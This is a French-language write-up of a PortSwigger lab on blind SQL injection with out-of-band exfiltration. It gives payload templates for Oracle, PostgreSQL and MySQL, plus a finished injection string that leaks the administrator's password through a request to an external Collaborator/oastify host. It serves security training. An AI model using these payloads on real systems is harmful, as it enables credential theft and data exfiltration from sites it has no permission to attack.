---
icon: database
---

# Exfiltration de données via canal OOB en injection SQL

### Blind SQL injection with out-of-band data exfiltration

{% embed url="https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration" %}

Ce laboratoire contient une vulnérabilité d’injection SQL aveugle. L’application utilise un cookie de tracking pour l’analytics et exécute une requête SQL contenant la valeur du cookie soumis.\
La requête SQL est exécutée de façon asynchrone et n’affecte pas la réponse de l’application. Toutefois, il est possible de déclencher des interactions hors-bande (out-of-band) avec un domaine externe.\
La base de données contient une table distincte nommée `users`, avec des colonnes `username` et `password`. Il faut exploiter la vulnérabilité SQL aveugle pour découvrir le mot de passe de l’utilisateur `administrator`.

* Oracle

{% code overflow="wrap" %}
```sql
SELECT EXTRACTVALUE(
  xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),
  '/l')
FROM dual
```
{% endcode %}

* PostgresSQL

```sql
SELECT into p (SELECT YOUR-QUERY-HERE);
c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';
execute c;
END;
$$ language plpgsql security definer;
SELECT f();
```

* Mysql

```sql
SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'
```

Récupérer le mot de passe de l’administrateur (`SELECT password FROM users WHERE username = 'administrator'`)

{% code overflow="wrap" %}
```sql
' union SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://'||(select password from users where username='administrator')||'.qnhdkeii23lhv8cats06caltuk0bo8cx.oastify.com/"> %25remote%3b]>'),'/l') FROM dual-- -
```
{% endcode %}
